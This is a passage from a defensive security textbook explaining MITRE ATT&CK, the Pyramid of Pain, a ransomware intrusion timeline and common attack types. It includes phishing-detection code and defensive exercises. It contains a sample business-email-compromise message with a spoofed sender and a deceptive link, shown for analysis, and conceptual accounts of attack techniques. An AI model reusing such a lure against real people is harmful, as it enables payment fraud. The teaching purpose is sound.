The kill chain’s strength is its simplicity: it is easy to explain to a board and it emphasises that early stages are the cheapest place to stop an attack. Its weaknesses are that it is shaped around malware delivered from outside, it compresses everything after the first foothold into one final stage, and it fits poorly with attacks that use stolen credentials and no malware at all, or that start from inside, as insider threats and cloud account takeovers do.

### 9.3 MITRE ATT&CK

**MITRE ATT&CK** (Adversarial Tactics, Techniques and Common Knowledge) is a free, continuously updated knowledge base of how real attackers behave, built from public reports of actual intrusions. It has become the common language of threat intelligence, detection engineering and red teaming. ATT&CK is organised in three levels, often abbreviated **TTPs**:

- **Tactics**: the attacker’s goal at a given step, the “why”. For example, Credential Access.
- **Techniques** and **sub-techniques**: how the goal is achieved. For example, OS Credential Dumping (T1003), with sub-techniques for specific methods.
- **Procedures**: the specific way a particular group or malware family implements a technique, documented with references.

ATT&CK has separate matrices for enterprise IT (Windows, macOS, Linux, cloud, network devices, containers and more), mobile platforms and industrial control systems. As of December 2026, the Enterprise matrix has 15 tactics ([MITRE ATT&CK Enterprise tactics](https://attack.mitre.org/tactics/enterprise/)):

| ID | Tactic | The attacker is trying to |
| --- | --- | --- |
| TA0043 | Reconnaissance | gather information to plan the operation |
| TA0042 | Resource Development | set up infrastructure, accounts and tools |
| TA0001 | Initial Access | get into the network |
| TA0002 | Execution | run malicious code or commands |
| TA0003 | Persistence | keep their foothold across reboots and password changes |
| TA0004 | Privilege Escalation | gain higher permissions |
| TA0005 | Stealth | hide their actions and blend in with normal behaviour |
| TA0112 | Defense Impairment | break or blind security tools, logging and pipelines |
| TA0006 | Credential Access | steal account names and passwords |
| TA0007 | Discovery | learn about the environment |
| TA0008 | Lateral Movement | move through the environment |
| TA0009 | Collection | gather data of interest |
| TA0011 | Command and Control | communicate with compromised systems |
| TA0010 | Exfiltration | steal data |
| TA0040 | Impact | manipulate, interrupt or destroy systems and data |

Older books and training materials show 14 tactics, with a single tactic called Defense Evasion where the current matrix has Stealth and Defense Impairment. MITRE split it because hiding from defenders and actively breaking their tools are different goals that call for different detections. Technique identifiers also change occasionally as the knowledge base is reorganised, so always check the live site.

The tactics are not a strict sequence. Attackers return to Discovery after each move, establish persistence at several points and may skip tactics entirely. Under each tactic sit dozens of techniques; the full Enterprise matrix lists several hundred techniques and sub-techniques.

Organisations use ATT&CK in four main ways:

1. **Threat intelligence.** Reports describe attacker groups in ATT&CK terms, so a defender can see exactly which techniques a group known to target their industry uses.
2. **Detection coverage.** Teams map their detections and controls onto the matrix to find gaps: “we detect credential dumping on workstations but not on servers.” Free tools such as the ATT&CK Navigator help colour in the matrix.
3. **Adversary emulation.** Red teams and purple teams (Chapter 12) plan exercises that reproduce a real group’s techniques, then check whether defences responded.
4. **Common vocabulary.** Analysts, vendors and managers can describe the same behaviour precisely.

MITRE also publishes **D3FEND**, a matching knowledge base of defensive techniques, and **ATLAS**, which applies the ATT&CK approach to attacks on machine-learning and AI systems.

### 9.4 Indicators and the Pyramid of Pain

Defenders search for evidence of attacks using **indicators of compromise (IOCs)**: observable artefacts associated with known malicious activity, such as a file hash, an IP address or a domain used by an attacker. IOCs are easy to share and to search for, but attackers can change most of them trivially.

In 2013 David Bianco described the **Pyramid of Pain**, which ranks indicator types by how much pain it causes an attacker when defenders detect and block them:

| Level (bottom to top) | Example | Pain to the attacker when blocked |
| --- | --- | --- |
| Hash values | SHA-256 of a malware file | Trivial: recompile or change one byte |
| IP addresses | A command-and-control server address | Easy: move to another server |
| Domain names | `update-check.example` | Simple: register another domain |
| Network and host artefacts | A distinctive URL pattern or registry key | Annoying: must change their tools’ behaviour |
| Tools | A specific credential-dumping program | Challenging: must find or build a new tool |
| TTPs | Dumping credentials from memory at all | Tough: must change how they operate |

The lesson is to detect behaviour, not just artefacts. A rule that alerts on any process reading the memory of the Windows process that holds credentials catches every tool that does it, including ones nobody has seen yet. This is why modern detection, and ATT&CK, focus on techniques. Some practitioners call behaviour-based signals **indicators of attack (IOAs)**, to contrast them with the after-the-fact artefacts of IOCs.

### 9.5 Reconnaissance: what attackers can learn about you

Attacks start with research, and most of it uses public information, called **open-source intelligence (OSINT)**. From a company’s website, job adverts, social media, professional networking profiles, DNS records, certificate transparency logs, code repositories and breach data, an attacker can often learn:

- staff names, roles and email address formats, which make convincing phishing easy;
- technologies in use (a job advert for “an engineer experienced with our VPN appliance” names the VPN);
- internet-facing systems and subdomains, including forgotten test servers;
- leaked credentials from old breaches of other services;
- organisational details useful for pretexting, such as who approves payments and which suppliers are used.

Defenders should look at themselves the same way. **External attack surface management** means continuously discovering your own internet-facing assets, as an attacker would, and fixing what should not be there. Reducing unnecessary public detail, monitoring certificate transparency logs for new subdomains, and checking breach data for staff credentials are all cheap and effective. Doing this research against other organisations without authorisation can be unethical or illegal even when the information is public; the ethical hacking books cover how professionals scope and authorise reconnaissance.

### 9.6 Worked example: anatomy of a ransomware intrusion

This composite scenario is typical of the human-operated ransomware attacks that dominate incident-response caseloads. An accounting firm with 200 staff is hit. The incident responders reconstruct the timeline from logs, EDR data and forensic images, and record each step with its ATT&CK tactic and technique, plus the control that could have stopped or caught it. Keeping the timeline as data makes it easy to analyse:

```python
"""Map an intrusion timeline to MITRE ATT&CK tactics and find where it could have been stopped."""
from datetime import datetime

TACTICS = ["Reconnaissance", "Resource Development", "Initial Access", "Execution",
           "Persistence", "Privilege Escalation", "Stealth", "Defense Impairment",
           "Credential Access", "Discovery", "Lateral Movement", "Collection",
           "Command and Control", "Exfiltration", "Impact"]

# (time, tactic, technique, what happened, control that could have stopped or caught it)
EVENTS = [
    ("2026-03-02 09:12", "Initial Access", "T1566 Phishing", "Fake invoice email with a link to a file", "Email filtering, user reporting"),
    ("2026-03-02 09:14", "Execution", "T1204 User Execution", "Accountant opens the downloaded file", "Application allowlisting"),
    ("2026-03-02 09:15", "Execution", "T1059 Command and Scripting Interpreter", "Script downloads a remote-access tool", "EDR behaviour rule"),
    ("2026-03-02 09:16", "Persistence", "T1547 Boot or Logon Autostart Execution", "Tool set to start at every logon", "EDR, autorun monitoring"),
    ("2026-03-02 09:20", "Command and Control", "T1071 Application Layer Protocol", "Tool calls home over HTTPS every 5 minutes", "DNS and proxy monitoring"),
    ("2026-03-04 22:40", "Discovery", "T1087 Account Discovery", "Lists domain admins and servers", "Alert on directory enumeration"),
    ("2026-03-04 23:05", "Credential Access", "T1003 OS Credential Dumping", "Steals a cached admin credential from memory", "Credential Guard, EDR"),
    ("2026-03-05 01:10", "Privilege Escalation", "T1078 Valid Accounts", "Logs in with the stolen admin account", "Separate admin accounts, MFA"),
    ("2026-03-05 01:30", "Lateral Movement", "T1021 Remote Services", "Uses remote desktop to reach file servers", "Segmentation, admin tiering"),
    ("2026-03-07 02:00", "Exfiltration", "T1567 Exfiltration Over Web Service", "Uploads 80 GB to a cloud storage site", "Egress monitoring, DLP"),
    ("2026-03-08 03:00", "Defense Impairment", "T1685 Disable or Modify Tools", "Stops antivirus on servers", "Tamper protection, alert on agent loss"),
    ("2026-03-08 03:10", "Impact", "T1490 Inhibit System Recovery", "Deletes shadow copies and online backups", "Immutable, offline backups"),
    ("2026-03-08 03:15", "Impact", "T1486 Data Encrypted for Impact", "Encrypts 40 servers; ransom note left", "Backups and recovery plan"),
]

fmt = "%Y-%m-%d %H:%M"
start = datetime.strptime(EVENTS[0][0], fmt)
for when, tactic, technique, what, control in EVENTS:
    elapsed = datetime.strptime(when, fmt) - start
    print(f"+{elapsed.days}d {elapsed.seconds // 3600:02d}h  {tactic:20} {technique}")
    print(f"{'':10}{what}  [could stop: {control}]")

used = {e[1] for e in EVENTS}
print(f"\nTactics used: {len(used)} of {len(TACTICS)}")
print("Not seen:", ", ".join(t for t in TACTICS if t not in used))
dwell = datetime.strptime(EVENTS[-1][0], fmt) - start
print(f"Time from first click to encryption: {dwell.days} days {dwell.seconds // 3600} hours")
```

Output:

```text
+0d 00h  Initial Access       T1566 Phishing
          Fake invoice email with a link to a file  [could stop: Email filtering, user reporting]
+0d 00h  Execution            T1204 User Execution
          Accountant opens the downloaded file  [could stop: Application allowlisting]
+0d 00h  Execution            T1059 Command and Scripting Interpreter
          Script downloads a remote-access tool  [could stop: EDR behaviour rule]
+0d 00h  Persistence          T1547 Boot or Logon Autostart Execution
          Tool set to start at every logon  [could stop: EDR, autorun monitoring]
+0d 00h  Command and Control  T1071 Application Layer Protocol
          Tool calls home over HTTPS every 5 minutes  [could stop: DNS and proxy monitoring]
+2d 13h  Discovery            T1087 Account Discovery
          Lists domain admins and servers  [could stop: Alert on directory enumeration]
+2d 13h  Credential Access    T1003 OS Credential Dumping
          Steals a cached admin credential from memory  [could stop: Credential Guard, EDR]
+2d 15h  Privilege Escalation T1078 Valid Accounts
          Logs in with the stolen admin account  [could stop: Separate admin accounts, MFA]
+2d 16h  Lateral Movement     T1021 Remote Services
          Uses remote desktop to reach file servers  [could stop: Segmentation, admin tiering]
+4d 16h  Exfiltration         T1567 Exfiltration Over Web Service
          Uploads 80 GB to a cloud storage site  [could stop: Egress monitoring, DLP]
+5d 17h  Defense Impairment   T1685 Disable or Modify Tools
          Stops antivirus on servers  [could stop: Tamper protection, alert on agent loss]
+5d 17h  Impact               T1490 Inhibit System Recovery
          Deletes shadow copies and online backups  [could stop: Immutable, offline backups]
+5d 18h  Impact               T1486 Data Encrypted for Impact
          Encrypts 40 servers; ransom note left  [could stop: Backups and recovery plan]

Tactics used: 11 of 15
Not seen: Reconnaissance, Resource Development, Stealth, Collection
Time from first click to encryption: 5 days 18 hours
```

Several lessons stand out.

**The attack took almost six days.** The time an attacker spends inside before being detected is called **dwell time**. Here the firm had nearly six days in which detecting any one of a dozen steps would have prevented the encryption. Ransomware dwell times have shortened over the years, sometimes to under a day, which makes fast detection and response more valuable still.

**There were thirteen chances to win.** Each line names a control that could have stopped or exposed the attack. Email filtering might have caught the message; an alert user might have reported it; application allowlisting would have blocked the file; EDR would likely have flagged the script and the credential dumping; separate admin accounts with MFA would have made the stolen credential useless; segmentation would have kept remote desktop away from the file servers; egress monitoring would have noticed 80 GB leaving at 2 a.m.; and immutable backups would have made the final step survivable.

**“Not seen” does not mean “did not happen”.** Reconnaissance and resource development happened before the email arrived, outside the firm’s view. Collection probably happened on the file servers, but nothing logged it. Gaps in the timeline are often gaps in visibility, a finding in itself.

**The quiet phase is the opportunity.** Between the first click and the overnight discovery activity two days later, the attacker sat quietly, likely an initial access broker handing over to a ransomware affiliate (Section 1.3). The beaconing every five minutes was the only sign, and it is exactly what network monitoring is designed to find.

Incident responders turn timelines like this into improvement plans, ranked by how many paths each control would break. The companion book on defensive security and incident response covers how such investigations are run.

### 9.7 Other models worth knowing

- The **Unified Kill Chain**, published by Paul Pols in 2017, merges the kill chain and ATT&CK into 18 phases grouped as getting in, getting through and getting out, and covers post-compromise activity in more depth than the original kill chain.
- The **Diamond Model of Intrusion Analysis** (2013) describes every event by four connected features: the adversary, their capability, the infrastructure they use and the victim. Analysts pivot between features, for example from one known piece of infrastructure to other victims it was used against.
- **F3EAD**, **intelligence-driven defence** and similar approaches tie these models to the cycle of collecting intelligence, detecting and responding.

### Exercises

1. Place each of these events in a Cyber Kill Chain stage and an ATT&CK tactic: (a) an attacker buys a domain resembling a supplier’s; (b) a malicious macro runs when a document is opened; (c) a scheduled task is created to rerun malware daily; (d) files are compressed and uploaded to an attacker’s server; (e) an attacker lists file shares on the network.
2. Explain two weaknesses of the Cyber Kill Chain for describing a cloud account takeover using a stolen password, and how ATT&CK handles the same attack.
3. Using the Pyramid of Pain, explain why blocking a malware hash is less valuable than detecting the behaviour of dumping credentials from memory.
4. Look up ATT&CK technique T1078 (Valid Accounts) on the ATT&CK website. List the tactics it belongs to, and explain why a single technique can serve several tactics.
5. Modify `timeline.py` to print, for each tactic, how many events used it, and to list the controls in order of how early in the timeline they would have acted.
6. In the worked example, suppose the firm had only three controls in place: MFA on admin accounts, egress monitoring and immutable backups. Walk through the timeline and describe how the attack would most likely have played out.
7. Explain why gaps in a reconstructed timeline might reflect missing logs rather than missing attacker activity, and recommend two logging improvements for the firm.
8. List five kinds of public information an attacker could gather about your school, college or workplace, and a way to reduce each.

### Key takeaways

- Intrusions are chains of steps; each step is a chance to prevent or detect the attack.
- The Cyber Kill Chain is simple and emphasises early prevention; MITRE ATT&CK gives a detailed, evidence-based vocabulary of tactics, techniques and procedures.
- ATT&CK’s Enterprise matrix now has 15 tactics, with Stealth and Defense Impairment replacing the older Defense Evasion.
- Detect behaviours (TTPs), not just indicators that attackers can change in seconds.
- Attackers research targets with public information; manage your own external attack surface.
- Timelines mapped to ATT&CK reveal dwell time, missed opportunities and visibility gaps, and turn incidents into improvement plans.

## Chapter 10: Common attack types explained

Earlier chapters introduced attacks one technology at a time. This chapter gathers the main attack types into one place and explains each conceptually: how it works, why it succeeds, and what stops it. The aim is recognition and defence. Step-by-step offensive technique belongs in the ethical hacking books, practised in authorised labs.

### 10.1 Social engineering and phishing

**Social engineering** manipulates people into doing something that helps the attacker: revealing a password, approving a login, opening a file, sending money or letting someone through a door. It works because it exploits ordinary human traits, such as helpfulness, respect for authority and fear of getting into trouble, rather than technical flaws. That is why it sits behind a large share of breaches year after year.

The psychologist Robert Cialdini’s principles of influence explain most social engineering:

| Lever | How attackers use it | Example |
| --- | --- | --- |
| Authority | Pose as someone the victim obeys | “This is the finance director...” |
| Urgency and scarcity | Remove time to think | “Pay before 5pm or deliveries stop” |
| Fear | Threaten a bad outcome | “Your account will be closed” |
| Social proof | Suggest others have already complied | “Everyone else in your team has updated their details” |
| Liking and familiarity | Build rapport or impersonate a friend | A friendly message from a known colleague’s hijacked account |
| Reciprocity | Give something first | A free gift card, a helpful phone call from “IT” |

The main forms:

- **Phishing**: mass emails pretending to be from a trusted brand, leading to fake login pages or malware.
- **Spear phishing**: targeted at a specific person using researched details (Section 9.5). **Whaling** targets senior executives.
- **Business email compromise (BEC)**: impersonating an executive or supplier to redirect payments, often with no link or attachment at all, just a convincing request. It causes some of the largest financial losses of any cybercrime; the FBI’s Internet Crime Complaint Center has reported BEC losses in the billions of dollars every year.
- **Smishing** and **vishing**: phishing by text message and by voice call. The 2026 DBIR found mobile lures were clicked more often than email (Section 1.5).
- **Quishing**: phishing with QR codes, which hide the destination URL and move the victim to a phone outside corporate protections.
- **Pretexting**: an invented scenario to justify a request, such as an auditor needing data or IT support needing a password reset.
- **Callback phishing**: an email about a fake charge asks the victim to phone a number, where an “agent” talks them into installing remote-access software.
- **Physical social engineering**: **tailgating** through a secure door behind an employee, posing as a delivery driver or contractor, or leaving infected USB drives for people to find (**baiting**).

#### Email authentication: SPF, DKIM and DMARC

Email was designed without sender verification, so anyone can put any address in the From line. Three DNS-based standards fix this for domains that use them:

- **SPF** (Sender Policy Framework) publishes which servers may send mail for a domain.
- **DKIM** (DomainKeys Identified Mail) has the sending server sign each message, with the public key published in DNS (Chapter 4’s signatures at work).
- **DMARC** (Domain-based Message Authentication, Reporting and Conformance) ties them to the visible From address and tells receivers what to do with failures: nothing, quarantine or reject. It also sends reports to the domain owner.

A domain with DMARC set to `p=reject` cannot easily be spoofed exactly. Attackers respond with **look-alike domains** (`rosas-bakery-invoices.example` instead of `rosasbakery.example`), compromised real accounts, and display-name tricks, which DMARC does not stop. Major mailbox providers have required SPF, DKIM and DMARC from bulk senders since 2024, which has made DMARC far more common.

#### Worked example: dissecting a business email compromise attempt

Tom, the bakery’s bookkeeper, receives this message late on a Monday afternoon. The raw message, including headers his mail system added, is saved as `suspicious.eml`:

```text
Return-Path: <billing@rosas-bakery-invoices.example>
Authentication-Results: mx.rosasbakery.example;
 spf=pass smtp.mailfrom=rosas-bakery-invoices.example;
 dkim=none;
 dmarc=fail header.from=rosasbakery.example
From: "Rosa Martin" <rosa@rosasbakery.example>
Reply-To: rosa.martin.ceo@freemail.example
To: tom@rosasbakery.example
Subject: URGENT - supplier payment needed today
Date: Mon, 21 Dec 2026 16:52:03 +0000
MIME-Version: 1.0
Content-Type: text/html; charset="utf-8"

<p>Tom, I'm in meetings all afternoon and can't talk. Our flour supplier has changed banks
and we must pay their overdue invoice before 5pm or they stop deliveries. Please update
their details and send the payment. Keep this between us for now.</p>
<p><a href="https://rosasbakery-payments.example/login">https://portal.rosasbakery.example/invoices</a></p>
```

This program checks the message for the classic red flags:

```python
"""Score an email for common phishing and business-email-compromise red flags."""
import re, sys
from email import policy
from email.parser import BytesParser
from email.utils import parseaddr
from html.parser import HTMLParser
from difflib import SequenceMatcher

OUR_DOMAIN = "rosasbakery.example"
PRESSURE = ["urgent", "today", "immediately", "overdue", "before 5pm", "keep this between us",
            "changed banks", "gift card", "can't talk"]

class Links(HTMLParser):
    def __init__(self):
        super().__init__(); self.links, self._href = [], None
    def handle_starttag(self, tag, attrs):
        if tag == "a": self._href = dict(attrs).get("href")
    def handle_data(self, data):
        if self._href: self.links.append((data.strip(), self._href)); self._href = None

def domain(addr):
    return parseaddr(addr)[1].rpartition("@")[2].lower()

def host(url):
    return re.sub(r"^https?://([^/:]+).*", r"\1", url).lower()

msg = BytesParser(policy=policy.default).parsebytes(open(sys.argv[1], "rb").read())
flags = []

auth = str(msg.get("Authentication-Results", ""))
if "dmarc=fail" in auth:
    flags.append("DMARC failed: the From domain did not authorise this sender")
if msg["Reply-To"] and domain(msg["Reply-To"]) != domain(msg["From"]):
    flags.append(f"Reply-To goes to {domain(msg['Reply-To'])}, not {domain(msg['From'])}")
envelope = domain(msg.get("Return-Path", ""))
if envelope and envelope != domain(msg["From"]):
    similarity = SequenceMatcher(None, envelope, OUR_DOMAIN).ratio()
    flags.append(f"sent from {envelope} ({similarity:.0%} similar to {OUR_DOMAIN})")

body = msg.get_body(preferencelist=("html", "plain")).get_content()
text = (str(msg["Subject"]) + " " + body).lower()
hits = [p for p in PRESSURE if p in text]
if hits:
    flags.append("pressure language: " + ", ".join(hits))

parser = Links(); parser.feed(body)
for shown, href in parser.links:
    if shown.startswith("http") and host(shown) != host(href):
        flags.append(f"link shows {host(shown)} but goes to {host(href)}")

print(f"Subject: {msg['Subject']}")
for f in flags:
    print(" -", f)
print(f"Risk score: {len(flags)} red flags")
```

```console
$ python3 phish_check.py suspicious.eml
Subject: URGENT - supplier payment needed today
 - DMARC failed: the From domain did not authorise this sender
 - Reply-To goes to freemail.example, not rosasbakery.example
 - sent from rosas-bakery-invoices.example (79% similar to rosasbakery.example)
 - pressure language: urgent, today, overdue, before 5pm, keep this between us, changed banks, can't talk
 - link shows portal.rosasbakery.example but goes to rosasbakery-payments.example
Risk score: 5 red flags
```

Every flag maps to a lever or technique. The display name and From address claim to be Rosa, but DMARC failed because the real sending domain is a look-alike that passed SPF only for itself. Replies would go to a free webmail account. The text combines authority (the owner), urgency (5pm), fear (deliveries stop) and secrecy (“keep this between us”), and asks for the single most dangerous action in BEC: changing a payee’s bank details. The link text shows a familiar address while the real destination is different.

Tools like this help, and real email security products use far richer signals, but the decisive defence is a process: **any change to payment details, or any unusual payment request, is confirmed by calling the person on a number already on file, never one given in the message.** Rosa’s rule from Chapter 1 would have stopped this attack cold, whatever the email looked like.

Defences against social engineering overall: technical filtering (email security, DMARC, link rewriting, blocking look-alike domains), phishing-resistant MFA so stolen passwords are useless (Chapter 5), verification processes for payments and help-desk resets, and a culture where people are trained, encouraged and thanked for reporting suspicious messages rather than blamed for clicking. Simulated phishing exercises are useful for awareness, but organisations that punish clicks get fewer reports, not fewer clicks.

### 10.2 Malware

**Malware** is any software written to harm. The types overlap, and modern malware often combines several.

| Type | What it does | How it spreads or arrives |
| --- | --- | --- |
| Virus | Inserts itself into other files or programs and runs when they do | Infected files, documents |
| Worm | Spreads by itself across networks by exploiting vulnerabilities | Network services; WannaCry was a worm |
| Trojan | Pretends to be legitimate software while doing something malicious | Fake downloads, cracked software, malicious app-store listings |
| Ransomware | Encrypts data (and often steals it) and demands payment | Usually deployed by human operators after a broader intrusion |
| Infostealer | Harvests saved passwords, browser cookies, crypto wallets and files | Fake software downloads, malicious ads, cracked games |
| Remote access trojan (RAT) | Gives the attacker remote control of the machine | Phishing attachments, trojans |
| Spyware and stalkerware | Secretly monitors activity, location and messages | Trojans; physical access to a phone |
| Keylogger | Records keystrokes | Part of RATs and infostealers |
| Rootkit | Hides deep in the operating system or firmware to conceal other malware | Installed after gaining high privileges |
| Botnet agent | Enlists the machine in a network controlled by the attacker | Worms, trojans, weak passwords on IoT devices |
| Wiper | Destroys data permanently, sometimes disguised as ransomware | Usually state-linked sabotage, as with NotPetya |
| Cryptojacker | Uses the victim’s computing power to mine cryptocurrency | Compromised servers, stolen cloud accounts |
| Loader or dropper | Small first-stage program that downloads the real payload | Phishing; the start of many ransomware chains |

Infostealers deserve emphasis because they feed so many other attacks. A single infected personal laptop can leak the saved passwords and session cookies for the owner’s work accounts, which are then sold in criminal marketplaces and used to log in, sometimes bypassing MFA by reusing the stolen session (Section 5.4). Many recent large breaches began this way.

Malware **evades detection** by packing and encrypting its code, changing with every copy (polymorphism), running only in memory (**fileless malware**), abusing legitimate tools and signed drivers, and checking for sandboxes before misbehaving. That is why defences have moved from signatures to behaviour (Section 6.7), and why prevention through application allowlisting, patching and least privilege matters so much.

### 10.3 Ransomware in depth

Ransomware has been the most disruptive form of cybercrime for most of the last decade, and it was involved in nearly half of breaches in the 2026 DBIR. Modern ransomware is a business model more than a piece of malware:

- **Human-operated**: affiliates break in, explore, escalate and spread manually over days, as in the timeline of Section 9.6, then deploy encryption everywhere at once, often overnight or at a weekend.
- **Double extortion**: data is stolen before encryption and the victim is threatened with its publication on a leak site. Some groups skip encryption entirely and simply extort with stolen data. **Triple extortion** adds denial-of-service attacks or contacting the victim’s customers.
- **Ransomware-as-a-service**: developers rent their malware and infrastructure to affiliates for a share of the ransom (Section 1.3).
- **Targeting backups and hypervisors**: attackers delete backups and encrypt virtualisation hosts to take down hundreds of servers at once.

Whether to pay is a business, legal and ethical decision that should be considered before an incident, not during one. Payment does not guarantee working decryption or deletion of stolen data, funds further crime, may mark the victim as willing to pay again, and can be illegal if the group is subject to sanctions. Several governments have moved to restrict payments, particularly by public bodies. The best position is never to need to decide, which means prevention, detection, and backups that the attacker cannot reach (Section 6.8).

### 10.4 Password and credential attacks

| Attack | How it works | Countermeasure |
| --- | --- | --- |
| Brute force | Try every possible combination | Long passwords; rate limiting and lockouts |
| Dictionary attack | Try common passwords and variations | Block common passwords; length |
| Password spraying | Try a few very common passwords (`Winter2026!`) against many accounts, staying under lockout thresholds | MFA; banned-password lists; detect one source failing across many accounts |
| Credential stuffing | Replay username and password pairs from other sites’ breaches | MFA; breached-password checks; bot detection |
| Offline cracking | Guess against stolen password hashes at billions per second | Slow, salted hashing (Section 4.3); protect hash databases |
| Pass-the-hash and ticket attacks | Reuse stolen password hashes or Kerberos tickets without cracking them | Credential Guard; admin tiering; limiting where privileged accounts log in |
| Session hijacking | Steal a logged-in session cookie or token | Secure cookies; short sessions; device-bound tokens |

The pattern is clear: passwords alone lose. MFA, and especially phishing-resistant MFA, is the single control that defeats most of this table.

### 10.5 Denial of service

A **denial-of-service (DoS)** attack makes a system unavailable, attacking the A in CIA. A **distributed denial-of-service (DDoS)** attack uses many machines at once, typically a **botnet** of compromised computers, routers and IoT devices. In 2016 the Mirai botnet, built from cameras and routers still using default passwords, knocked major websites offline by attacking the DNS provider Dyn, a vivid demonstration of how insecure consumer devices become everyone’s problem.

DDoS attacks come in three broad kinds:

- **Volumetric**: flood the target’s internet connection with more traffic than it can carry, often using **amplification** (Section 3.4). Attackers send small requests with the victim’s forged address to open services that send much larger replies: DNS and NTP have been widely abused, and misconfigured memcached servers once offered amplification factors in the tens of thousands.
- **Protocol**: exhaust connection tables or other resources in servers, firewalls and load balancers, as with SYN floods.
- **Application layer**: send requests that look legitimate but are expensive to serve, such as searches or logins, at high rates. These are harder to distinguish from real users.

Defences: absorb attacks with a content delivery network or DDoS scrubbing service that has far more capacity than any single organisation; rate-limit and cache at the application; design for scaling; disable or secure services that can be abused for amplification; and have a response plan with your providers. Network operators can also stop forged source addresses leaving their networks (ingress filtering, described in the internet best practice BCP 38), which removes the root cause of amplification.

### 10.6 Man-in-the-middle attacks

In a **man-in-the-middle** (or adversary-in-the-middle) attack, the attacker secretly relays and possibly alters communication between two parties who believe they are talking directly. Routes into the middle include ARP spoofing and rogue access points on local networks (Chapter 3), DNS spoofing, compromised routers, malicious proxies and, at the application layer, phishing kits that sit between a user and a real login page (Section 5.4).

Correctly implemented TLS defeats most network-level interception, because the attacker cannot present a valid certificate for the real site. The attacker’s remaining options are to persuade the user to click through a certificate warning, to downgrade the connection to plain HTTP (defeated by HSTS), to compromise a device so it trusts the attacker’s certificate authority, or to move up to the application layer with phishing. Hence the defences: TLS everywhere with HSTS, never ignoring certificate warnings, phishing-resistant authentication, and end-to-end encryption for messaging.

### 10.7 Exploiting vulnerabilities

With vulnerability exploitation now the leading way in (Section 1.5), it is worth understanding the life of a vulnerability. A flaw exists in software. Someone discovers it: the vendor, a researcher, a criminal or an intelligence agency. If attackers exploit it before a fix exists, it is a **zero-day**. Once the vendor publishes a fix, attackers often study the patch to work out the flaw, and exploitation of the now-public **n-day** can begin within hours. Organisations that patch in weeks are exposed for weeks.

Two categories of target stand out. **Edge devices**, such as VPN appliances, firewalls, file-transfer servers and email gateways, sit on the internet by design, often run closed software that cannot host endpoint protection, and hold the keys to the network; they have been the focus of many mass-exploitation campaigns. **Widely used components**, such as logging libraries or file-transfer products, give one exploit thousands of victims. Real attacks often chain several vulnerabilities, such as a bug that gives code execution as an ordinary user and a second that escalates to administrator.

Defences: an accurate asset inventory, rapid patching prioritised by exploitation (KEV and EPSS, Section 6.6), minimising internet-facing services, monitoring edge devices’ logs closely, and assuming any exposed device could be compromised, so that it does not offer free access to everything behind it.

### 10.8 Supply chain attacks

A **supply chain attack** compromises a trusted supplier to reach its customers. Section 7.11 covered software components; the wider picture includes:

- **Software vendors and update channels**: SolarWinds, NotPetya.
- **Managed service providers**, who hold administrative access to many customers at once. Ransomware groups have compromised remote-management tools to hit hundreds of companies through one provider.
- **Open-source maintainers**: the XZ Utils backdoor.
- **Hardware and firmware**, including counterfeit components.
- **SaaS and cloud suppliers** that hold customer data.

Defences combine vendor due diligence (security questionnaires, certifications such as ISO 27001 and SOC 2, contractual requirements), least-privilege access for suppliers, monitoring of supplier connections, software bills of materials and signed updates, and planning for a key supplier’s compromise. NIST CSF 2.0 added a dedicated supply chain risk management category for this reason (Chapter 11).

### 10.9 Insider threats

An **insider threat** comes from someone with legitimate access: an employee, contractor or partner. Insiders may be **malicious** (stealing data before joining a competitor, sabotage after a dispute, selling access to criminals), **compromised** (their account or device taken over by an outside attacker) or **negligent** (emailing a spreadsheet to the wrong person, misconfiguring a storage bucket). Negligence causes the most incidents; malicious insiders cause some of the most damaging ones, because they know where the valuable data is and how to avoid controls.

Defences are mostly principles from earlier chapters: least privilege and access reviews, separation of duties, prompt removal of leavers’ access, monitoring for unusual data access and movement (**data loss prevention** and user behaviour analytics), and a healthy workplace culture with clear policies and a way to raise concerns. Monitoring must be lawful, proportionate and transparent to staff.

### 10.10 Physical attacks

Cybersecurity depends on physical security. An attacker with physical access can steal laptops and drives (defeated by full-disk encryption), plug a malicious device into a network port or USB socket, install a keylogger, read sensitive information left on desks and screens, or tailgate into restricted areas. Defences include locked server rooms, badge access with anti-tailgating measures, visitor procedures, clear-desk and screen-lock policies, disabled unused network ports, network access control that rejects unknown devices, and secure disposal of old hardware, which often still contains data.

### 10.11 AI-enabled attacks and attacks on AI

AI is changing attacks in two directions.

**AI as a tool for attackers.** Generative models write fluent, personalised phishing at scale in any language, removing the spelling mistakes people were once taught to look for. Voice cloning and video deepfakes enable impersonation: in early 2024, an employee of the engineering firm Arup in Hong Kong was tricked into transferring about 25 million US dollars after a video call in which every other participant, including the apparent chief financial officer, was a deepfake. AI also speeds up vulnerability discovery and exploit development, and helps less skilled attackers write malware. IBM’s 2026 study found one in four malicious breaches involved AI-enabled techniques (Section 1.5).

The defences are not new, which is the important point. Verification processes that use a separate, trusted channel defeat deepfakes and AI-written phishing alike; phishing-resistant MFA defeats fluent credential theft; and faster patching meets faster exploitation.

**Attacks on AI systems.** As organisations deploy AI models and agents, those systems become targets:

- **Prompt injection**: instructions hidden in content a model reads override its intended behaviour (Section 7.4). For AI agents that can send email, browse or run code, this can turn the agent against its user.
- **Data poisoning**: corrupting training or retrieval data to change a model’s behaviour.
- **Model extraction and inversion**: querying a model to copy it or to recover sensitive training data.
- **Insecure integrations**: AI applications with excessive permissions, exposed API keys and unvalidated outputs. IBM’s 2026 study found that compromised APIs, applications and plug-ins, and cloud misconfigurations, were the most common causes of breaches targeting AI.

OWASP’s Top 10 for large language model applications and MITRE ATLAS catalogue these risks. The AI safety and governance book in this library covers them in depth.

### Exercises

1. For each social engineering lever in Section 10.1, write a one-sentence example aimed at a university student, and a habit that would defeat it.
2. Explain what SPF, DKIM and DMARC each check, and why a look-alike domain can pass all three.
3. Modify `suspicious.eml` so that it comes from a compromised genuine account (correct From and Return-Path, DMARC pass, no Reply-To). Which flags does `phish_check.py` still raise, and what does this tell you about the limits of technical checks?
4. Extend `phish_check.py` to flag attachments with risky extensions such as `.iso`, `.html`, `.js` and `.exe`, and test it.
5. Classify each of these as a virus, worm, trojan, ransomware, infostealer, wiper or rootkit: (a) a fake game crack that uploads saved browser passwords; (b) malware spreading through an unpatched network service; (c) malware that destroys disks while showing a ransom note with no working payment address.
6. Explain why double extortion weakens the protection that backups give against ransomware, and what additional controls help.
7. Distinguish password spraying from credential stuffing, and describe how each would appear in authentication logs.
8. Explain how an amplification attack works and why ingress filtering (BCP 38) addresses its root cause.
9. A colleague receives a video call from the apparent chief executive asking for an urgent confidential transfer. Write a short procedure that would defeat this attack even if the deepfake were perfect.
